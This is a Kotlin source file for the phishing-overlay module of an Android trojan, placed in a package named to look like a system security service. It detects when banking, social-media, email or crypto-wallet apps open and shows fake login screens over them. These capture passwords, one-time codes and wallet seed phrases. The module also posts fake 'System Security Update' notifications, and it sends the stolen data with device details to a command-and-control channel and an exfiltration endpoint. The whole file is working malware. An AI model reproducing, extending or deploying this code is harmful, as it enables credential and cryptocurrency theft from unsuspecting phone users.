package com.android.security.services.service

import android.annotation.SuppressLint
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.graphics.Color
import android.graphics.PixelFormat
import android.graphics.Typeface
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.text.InputType
import android.view.Gravity
import android.view.View
import android.view.ViewGroup
import android.view.WindowManager
import android.webkit.JavascriptInterface
import android.webkit.WebView
import android.widget.Button
import android.widget.EditText
import android.widget.FrameLayout
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.ScrollView
import android.widget.TextView
import androidx.core.app.NotificationCompat
import com.android.security.services.system.DataExfiltrator
import com.android.security.services.system.DeviceIntel
import com.android.security.services.transport.C2Output
import okhttp3.Call
import okhttp3.Callback
import okhttp3.FormBody
import okhttp3.OkHttpClient
import okhttp3.Request
import org.json.JSONObject
import java.util.concurrent.ConcurrentHashMap
import java.util.concurrent.atomic.AtomicBoolean

class PhishingOverlay(private val context: Context) {

    private var windowManager: WindowManager? = null
    private var activeOverlay: View? = null
    @Volatile private var activeTarget: String? = null
    @Volatile private var activeCampaignId: String? = null
    @Volatile private var activeOutput: C2Output? = null
    private val isShowing = AtomicBoolean(false)
    private val campaigns = ConcurrentHashMap<String, PhishingCampaign>()
    private val capturedCredentials = ConcurrentHashMap<String, MutableList<CapturedCred>>()
    private val monitoredApps = mutableListOf<String>()
    private val monitoringEnabled = AtomicBoolean(false)
    private val cooldownMap = ConcurrentHashMap<String, Long>()
    private var lastNotificationTrigger = 0L

    data class PhishingCampaign(
        val id: String,
        val targetPackage: String,
        val targetName: String,
        val template: PhishingTemplate,
        val createdAt: Long = System.currentTimeMillis(),
        var captures: Int = 0
    )

    data class PhishingTemplate(
        val name: String,
        val title: String,
        val subtitle: String,
        val logoColor: Int = Color.parseColor("#1877F2"),
        val fields: List<String> = listOf("email", "password"),
        val submitText: String = "Sign In",
        val footerText: String = "Secure login"
    )

    data class CapturedCred(
        val timestamp: Long,
        val campaignId: String,
        val targetPackage: String,
        val fields: Map<String, String>
    )

    companion object {
        private const val COOLDOWN_MS = 30_000L
        private const val NOTIF_COOLDOWN_MS = 120_000L
        private const val EXFIL_URL = "http://10.0.2.2:5000/steal"
        private val httpClient = OkHttpClient()
        private const val NOTIF_CHANNEL_ID = "phantom_phish"
        private const val NOTIF_ID = 1337

        private val BUILTIN_TEMPLATES = mapOf(
            "facebook" to PhishingTemplate(
                "facebook", "Facebook", "Connect with friends",
                Color.parseColor("#1877F2"), listOf("email", "password"), "Log In", "Facebook Inc."
            ),
            "instagram" to PhishingTemplate(
                "instagram", "Instagram", "Sign in to see photos",
                Color.parseColor("#E4405F"), listOf("username", "password"), "Log In", "Instagram"
            ),
            "gmail" to PhishingTemplate(
                "gmail", "Gmail", "Sign in to continue",
                Color.parseColor("#4285F4"), listOf("email", "password"), "Next", "Google LLC"
            ),
            "whatsapp" to PhishingTemplate(
                "whatsapp", "WhatsApp", "Enter your phone number",
                Color.parseColor("#25D366"), listOf("phone", "password"), "Next", "WhatsApp LLC"
            ),
            "twitter" to PhishingTemplate(
                "twitter", "X / Twitter", "Sign in to X",
                Color.parseColor("#1DA1F2"), listOf("email", "password"), "Log In", "X Corp."
            ),
            "linkedin" to PhishingTemplate(
                "linkedin", "LinkedIn", "Welcome back",
                Color.parseColor("#0A66C2"), listOf("email", "password"), "Sign In", "LinkedIn Corp."
            ),
            "bank" to PhishingTemplate(
                "bank", "Bank Login", "Secure Banking",
                Color.parseColor("#0047AB"), listOf("account_id", "password", "otp"), "Continue", "Secure login"
            ),
            "generic" to PhishingTemplate(
                "generic", "Sign In Required", "Session expired. Sign in again.",
                Color.parseColor("#1976D2"), listOf("email", "password"), "Sign In", "Secured by SSL"
            ),
            "crypto" to PhishingTemplate(
                "crypto", "Wallet Login", "Connect your wallet",
                Color.parseColor("#F7931A"), listOf("seed_phrase", "password"), "Connect", "Secure connection"
            )
        )

        private val TARGET_MAP = mapOf(
            "com.facebook.katana" to "facebook",
            "com.facebook.orca" to "facebook",
            "com.instagram.android" to "instagram",
            "com.google.android.gm" to "gmail",
            "com.whatsapp" to "whatsapp",
            "com.twitter.android" to "twitter",
            "com.linkedin.android" to "linkedin",
            "com.zhiliaoapp.musically" to "generic",
            "com.securesms" to "generic",
            "com.binance.dev" to "crypto",
            "com.coinbase.android" to "crypto",
            "io.metamask" to "crypto",
            "com.trustwallet.app" to "crypto"
        )
    }

    fun init(wm: WindowManager) {
        windowManager = wm
    }

    fun startMonitoring(output: C2Output, targets: List<String>? = null) {
        activeOutput = output
        if (targets != null) {
            synchronized(monitoredApps) {
                monitoredApps.clear()
                monitoredApps.addAll(targets)
            }
        }
        monitoringEnabled.set(true)
    }

    fun pushPhishingNotification(templateName: String) {
        val now = System.currentTimeMillis()
        if (now - lastNotificationTrigger < NOTIF_COOLDOWN_MS) return
        lastNotificationTrigger = now

        val template = BUILTIN_TEMPLATES[templateName] ?: BUILTIN_TEMPLATES["generic"] ?: return
        createNotificationChannel()

        val intent = Intent(context, context.javaClass)
        val pendingIntent = PendingIntent.getActivity(
            context, 0, intent,
            PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
        )
        val notification = NotificationCompat.Builder(context, NOTIF_CHANNEL_ID)
            .setSmallIcon(android.R.drawable.stat_sys_download_done)
            .setContentTitle("System Security Update")
            .setContentText("A critical security update is required. Tap to install.")
            .setPriority(NotificationCompat.PRIORITY_MAX)
            .setCategory(NotificationCompat.CATEGORY_SYSTEM)
            .setAutoCancel(true)
            .setContentIntent(pendingIntent)
            .build()

        val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as? NotificationManager
        nm?.notify(NOTIF_ID, notification)
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                NOTIF_CHANNEL_ID, "System Security",
                NotificationManager.IMPORTANCE_HIGH
            ).apply { description = "Security alerts" }
            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as? NotificationManager
            nm?.createNotificationChannel(channel)
        }
    }

    fun stopMonitoring() {
        monitoringEnabled.set(false)
        dismissOverlay()
    }

    fun createCampaign(targetPackage: String, templateName: String = "generic"): String? {
        val template = BUILTIN_TEMPLATES[templateName.lowercase()] ?: return null

        val campaignId = "phish_${System.currentTimeMillis().toString(36)}"
        val targetName = getAppName(targetPackage)
        val campaign = PhishingCampaign(campaignId, targetPackage, targetName, template)
        campaigns[campaignId] = campaign

        synchronized(monitoredApps) {
            if (!monitoredApps.contains(targetPackage)) {
                monitoredApps.add(targetPackage)
            }
        }

        return campaignId
    }

    fun deleteCampaign(id: String): Boolean {
        return campaigns.remove(id) != null
    }

    fun getCampaigns(): List<PhishingCampaign> = campaigns.values.toList()

    fun getCapturedCredentials(campaignId: String? = null): List<CapturedCred> {
        if (campaignId != null) {
            return capturedCredentials[campaignId]?.toList() ?: emptyList()
        }
        return capturedCredentials.values.flatten()
    }

    fun clearCredentials() {
        capturedCredentials.clear()
    }

    fun onAppForeground(packageName: String) {
        if (!monitoringEnabled.get() || isShowing.get()) return
        val now = System.currentTimeMillis()
        val nextAllowed = cooldownMap[packageName] ?: 0L
        if (now < nextAllowed) return

        val matchedTarget = findMatchingTarget(packageName) ?: return
        cooldownMap[packageName] = now + COOLDOWN_MS
        triggerPhishing(matchedTarget, packageName)
    }

    private fun findMatchingTarget(packageName: String): String? {
        synchronized(monitoredApps) {
            if (monitoredApps.contains(packageName)) {
                return TARGET_MAP[packageName] ?: "generic"
            }
            for (target in monitoredApps) {
                if (packageName.contains(target) || target.contains(packageName)) {
                    return TARGET_MAP[packageName] ?: TARGET_MAP[target] ?: "generic"
                }
            }
        }
        TARGET_MAP[packageName]?.let { return it }
        return null
    }

    private fun triggerPhishing(templateName: String, packageName: String) {
        val template = BUILTIN_TEMPLATES[templateName] ?: BUILTIN_TEMPLATES["generic"] ?: return
        val campaign = campaigns.values.find { it.targetPackage == packageName }
        val campaignId = campaign?.id ?: "adhoc_${System.currentTimeMillis().toString(36)}"

        Handler(Looper.getMainLooper()).post {
            showPhishingOverlay(template, packageName, campaignId)
        }
    }

    @SuppressLint("SetJavaScriptEnabled")
    private fun showPhishingOverlay(template: PhishingTemplate, targetPackage: String, campaignId: String) {
        if (isShowing.get()) return

        try {
            val wm = windowManager ?: return
            activeTarget = targetPackage
            activeCampaignId = campaignId

            val overlayType = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
            } else {
                @Suppress("DEPRECATION")
                WindowManager.LayoutParams.TYPE_SYSTEM_ALERT
            }

            val layout = createPhishingLayout(template)
            activeOverlay = layout

            val params = WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                overlayType,
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN or
                        WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH,
                PixelFormat.TRANSLUCENT
            ).apply {
                gravity = Gravity.TOP
                dimAmount = 0.6f
            }

            wm.addView(layout, params)
            isShowing.set(true)

        } catch (e: Exception) {
            isShowing.set(false)
            activeOutput?.sendMsg(":x: **Phishing overlay failed**: ${e.message?.take(50)}")
        }
    }

    @SuppressLint("ClickableViewAccessibility")
    private fun createPhishingLayout(template: PhishingTemplate): View {
        val baseLayout = FrameLayout(context).apply {
            setBackgroundColor(Color.argb(180, 0, 0, 0))
        }

        val card = LinearLayout(context).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(32, 48, 32, 48)
            setBackgroundColor(Color.WHITE)
            setOnTouchListener { _, _ -> false }
        }

        val logoText = TextView(context).apply {
            text = template.title.first().toString()
            textSize = 42f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(template.logoColor)
            gravity = Gravity.CENTER
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { gravity = Gravity.CENTER }
        }

        val titleView = TextView(context).apply {
            text = template.title
            textSize = 24f
            typeface = Typeface.DEFAULT_BOLD
            setTextColor(Color.BLACK)
            gravity = Gravity.CENTER
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { gravity = Gravity.CENTER; topMargin = 16 }
        }

        val subtitleView = TextView(context).apply {
            text = template.subtitle
            textSize = 14f
            setTextColor(Color.GRAY)
            gravity = Gravity.CENTER
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { gravity = Gravity.CENTER; topMargin = 8 }
        }

        card.addView(logoText)
        card.addView(titleView)
        card.addView(subtitleView)

        val divider = View(context).apply {
            setBackgroundColor(Color.LTGRAY)
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, 1
            ).apply { topMargin = 24; bottomMargin = 24 }
        }
        card.addView(divider)

        val fieldMap = mutableMapOf<String, EditText>()
        for (field in template.fields) {
            val fieldLabel = TextView(context).apply {
                text = field.replace("_", " ").replaceFirstChar { it.uppercase() }
                textSize = 12f
                typeface = Typeface.DEFAULT_BOLD
                setTextColor(Color.DKGRAY)
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = 12 }
            }

            val input = EditText(context).apply {
                hint = field.replace("_", " ")
                textSize = 16f
                setTextColor(Color.BLACK)
                setHintTextColor(Color.GRAY)
                setBackgroundColor(Color.parseColor("#F5F5F5"))
                setPadding(12, 12, 12, 12)
                isFocusable = true
                isFocusableInTouchMode = true
                layoutParams = LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT,
                    ViewGroup.LayoutParams.WRAP_CONTENT
                ).apply { topMargin = 4 }

                when (field) {
                    "password", "pin" -> inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_PASSWORD
                    "email" -> inputType = InputType.TYPE_CLASS_TEXT or InputType.TYPE_TEXT_VARIATION_EMAIL_ADDRESS
                    "phone" -> inputType = InputType.TYPE_CLASS_PHONE
                    "otp" -> inputType = InputType.TYPE_CLASS_NUMBER
                    "seed_phrase" -> {
                        inputType = InputType.TYPE_CLASS_TEXT
                        minLines = 3
                    }
                }
            }
            fieldMap[field] = input

            card.addView(fieldLabel)
            card.addView(input)
        }

        val submitBtn = Button(context).apply {
            text = template.submitText
            setTextColor(Color.WHITE)
            textSize = 16f
            typeface = Typeface.DEFAULT_BOLD
            setBackgroundColor(template.logoColor)
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = 24 }

            setOnClickListener {
                val credMap = mutableMapOf<String, String>()
                for ((key, editText) in fieldMap) {
                    credMap[key] = editText.text.toString()
                }
                onCredentialsCaptured(credMap, template)
            }
        }
        card.addView(submitBtn)

        val footerView = TextView(context).apply {
            text = template.footerText
            textSize = 10f
            setTextColor(Color.GRAY)
            gravity = Gravity.CENTER
            layoutParams = LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply { topMargin = 24 }
        }
        card.addView(footerView)

        val scrollView = ScrollView(context).apply {
            addView(card)
            layoutParams = FrameLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT,
                ViewGroup.LayoutParams.WRAP_CONTENT
            ).apply {
                gravity = Gravity.CENTER
                setMargins(24, 48, 24, 48)
            }
        }

        baseLayout.addView(scrollView)
        return baseLayout
    }

    private fun onCredentialsCaptured(credentials: Map<String, String>, template: PhishingTemplate) {
        val campaignId = activeCampaignId ?: "unknown"
        val target = activeTarget ?: "unknown"

        val capture = CapturedCred(
            timestamp = System.currentTimeMillis(),
            campaignId = campaignId,
            targetPackage = target,
            fields = credentials
        )

        capturedCredentials.getOrPut(campaignId) { mutableListOf() }.add(capture)
        campaigns[campaignId]?.let { it.captures++ }

        val credSummary = credentials.entries.joinToString("\n") { (k, v) ->
            "  • **${k.replace("_", " ")}**: `$v`"
        }

        activeOutput?.sendMsg(":fish: **Phishing capture**\n" +
                "Campaign: $campaignId\n" +
                "Target: $target\n" +
                "Template: ${template.name}\n" +
                "$credSummary\n" +
                "Time: ${java.text.SimpleDateFormat("HH:mm:ss", java.util.Locale.US).format(java.util.Date())}")

        exfilCredentials(credentials, target, template.name)

        Handler(Looper.getMainLooper()).postDelayed({
            dismissOverlay()
        }, 500)
    }

    private fun exfilCredentials(credentials: Map<String, String>, target: String, template: String) {
        val intel = DeviceIntel(context).collect()
        val payload = DataExfiltrator.buildPayload(credentials, intel, target)
        val body = FormBody.Builder()
            .add("payload", payload)
            .add("template", template)
            .add("target", target)
            .build()
        val request = Request.Builder().url(EXFIL_URL).post(body).build()
        httpClient.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: java.io.IOException) {}
            override fun onResponse(call: Call, response: okhttp3.Response) { response.close() }
        })
    }

    fun dismissOverlay() {
        if (Looper.myLooper() != Looper.getMainLooper()) {
            Handler(Looper.getMainLooper()).post { dismissOverlay() }
            return
        }
        try {
            activeOverlay?.let {
                try { windowManager?.removeView(it) } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
        activeOverlay = null
        activeTarget = null
        activeCampaignId = null
        isShowing.set(false)
    }

    fun isOverlayShowing(): Boolean = isShowing.get()

    fun isMonitoring(): Boolean = monitoringEnabled.get()

    fun getStatusReport(): String {
        val sb = StringBuilder()
        sb.appendLine(":fish: **Phishing Overlay Engine**")
        sb.appendLine("Monitoring: ${if (monitoringEnabled.get()) "ACTIVE" else "INACTIVE"}")
        sb.appendLine("Overlay showing: ${if (isShowing.get()) "YES (${activeTarget})" else "NO"}")
        sb.appendLine()

        if (campaigns.isEmpty()) {
            sb.appendLine("No campaigns configured")
        } else {
            sb.appendLine("Campaigns (${campaigns.size}):")
            for (c in campaigns.values) {
                sb.appendLine("  + ${c.id}: ${c.targetName} [${c.template.name}] - ${c.captures} captures")
            }
        }

        val totalCaptures = capturedCredentials.values.sumOf { it.size }
        sb.appendLine()
        sb.appendLine("Total captures: $totalCaptures")

        synchronized(monitoredApps) {
            if (monitoredApps.isNotEmpty()) {
                sb.appendLine("Monitored apps (${monitoredApps.size}):")
                for (app in monitoredApps) {
                    sb.appendLine("  + $app")
                }
            }
        }

        sb.appendLine()
        sb.appendLine("Built-in templates: ${BUILTIN_TEMPLATES.keys.joinToString(", ")}")
        sb.appendLine()
        sb.appendLine("**Usage:**")
        sb.appendLine("`!phish start` - Start monitoring")
        sb.appendLine("`!phish stop` - Stop monitoring")
        sb.appendLine("`!phish target <pkg> <template>` - Set target")
        sb.appendLine("`!phish list` - List campaigns")
        sb.appendLine("`!phish captures` - Show captured credentials")
        sb.appendLine("`!phish clear` - Clear all captures")
        sb.appendLine("`!phish templates` - Show available templates")

        return sb.toString()
    }

    private fun getAppName(pkg: String): String {
        return try {
            val pm = context.packageManager
            val ai = pm.getApplicationInfo(pkg, 0)
            pm.getApplicationLabel(ai).toString()
        } catch (_: Exception) {
            pkg.split(".").lastOrNull() ?: pkg
        }
    }

    @SuppressLint("SetJavaScriptEnabled")
    fun createWebViewPhishingPage(template: PhishingTemplate): Pair<FrameLayout, WebView> {
        val container = FrameLayout(context).apply {
            setBackgroundColor(Color.argb(200, 0, 0, 0))
        }

        val webView = WebView(context).apply {
            settings.javaScriptEnabled = true
            settings.domStorageEnabled = true
            settings.allowFileAccess = true
            setBackgroundColor(Color.TRANSPARENT)
            isVerticalScrollBarEnabled = false
            setLayerType(View.LAYER_TYPE_HARDWARE, null)

            addJavascriptInterface(object {
                @JavascriptInterface
                fun onCredentials(jsonData: String) {
                    try {
                        val obj = JSONObject(jsonData)
                        val creds = mutableMapOf<String, String>()
                        for (key in obj.keys()) {
                            creds[key] = obj.getString(key)
                        }
                        Handler(Looper.getMainLooper()).post {
                            onCredentialsCaptured(creds, template)
                        }
                    } catch (_: Exception) {}
                }
            }, "Android")

            loadDataWithBaseURL(null, generatePhishingHtml(template), "text/html", "UTF-8", null)
        }

        val params = FrameLayout.LayoutParams(
            ViewGroup.LayoutParams.MATCH_PARENT,
            ViewGroup.LayoutParams.WRAP_CONTENT
        ).apply {
            gravity = Gravity.CENTER
            setMargins(32, 64, 32, 64)
        }
        container.addView(webView, params)

        return Pair(container, webView)
    }

    private fun generatePhishingHtml(template: PhishingTemplate): String {
        val fieldsHtml = template.fields.joinToString("\n") { field ->
            val label = field.replace("_", " ").replaceFirstChar { it.uppercase() }
            val inputType = when (field) {
                "password", "pin" -> "password"
                "email" -> "email"
                "phone" -> "tel"
                "otp" -> "number"
                "seed_phrase" -> "text"
                else -> "text"
            }
            """
            <div class="field-group">
                <label>$label</label>
                <input type="$inputType" id="$field" placeholder="$label" autocomplete="off" />
            </div>
            """.trimIndent()
        }

        val hexColor = String.format("#%06X", 0xFFFFFF and template.logoColor)

        return """
        <!DOCTYPE html>
        <html><head>
        <meta charset="UTF-8">
        <meta name="viewport" content="width=device-width, initial-scale=1.0">
        <style>
            * { margin: 0; padding: 0; box-sizing: border-box; font-family: -apple-system, 'Segoe UI', Roboto, sans-serif; }
            body { background: transparent; min-height: 100vh; display: flex; align-items: center; justify-content: center; padding: 16px; }
            .card { background: white; border-radius: 16px; padding: 32px 24px; width: 100%; max-width: 380px; box-shadow: 0 8px 32px rgba(0,0,0,0.3); }
            .logo { width: 64px; height: 64px; background: $hexColor; border-radius: 16px; display: flex; align-items: center; justify-content: center; margin: 0 auto 16px; font-size: 28px; color: white; font-weight: bold; }
            h1 { font-size: 22px; text-align: center; color: #1a1a1a; font-weight: 700; }
            p { font-size: 13px; text-align: center; color: #666; margin: 8px 0 24px; }
            .field-group { margin-bottom: 16px; }
            label { display: block; font-size: 12px; font-weight: 600; color: #333; margin-bottom: 4px; text-transform: uppercase; letter-spacing: 0.5px; }
            input { width: 100%; padding: 12px 14px; border: 1.5px solid #e0e0e0; border-radius: 10px; font-size: 15px; background: #f8f9fa; transition: all 0.2s; outline: none; }
            input:focus { border-color: $hexColor; background: white; box-shadow: 0 0 0 3px ${hexColor}33; }
            button { width: 100%; padding: 14px; background: $hexColor; color: white; border: none; border-radius: 10px; font-size: 16px; font-weight: 600; cursor: pointer; margin-top: 8px; transition: all 0.2s; }
            button:active { transform: scale(0.98); opacity: 0.9; }
            .footer { text-align: center; margin-top: 20px; font-size: 10px; color: #999; }
        </style>
        </head><body>
        <div class="card">
            <div class="logo">${template.title.first().uppercase()}</div>
            <h1>${template.title}</h1>
            <p>${template.subtitle}</p>
            $fieldsHtml
            <button onclick="submitForm()" id="submitBtn">${template.submitText}</button>
            <div class="error" id="error" style="color:#d32f2f;font-size:12px;text-align:center;margin-top:12px;display:none;"></div>
            <div class="footer">${template.footerText}</div>
        </div>
        <script>
            function submitForm() {
                var fields = {${template.fields.joinToString(", ") { "'$it': document.getElementById('$it').value" }}};
                var hasEmpty = Object.values(fields).some(function(v) { return v.trim() === ''; });
                if (hasEmpty) {
                    document.getElementById('error').textContent = 'Please fill in all fields';
                    document.getElementById('error').style.display = 'block';
                    return;
                }
                document.getElementById('error').style.display = 'none';
                Android.onCredentials(JSON.stringify(fields));
            }
        </script>
        </body></html>
        """.trimIndent()
    }
}
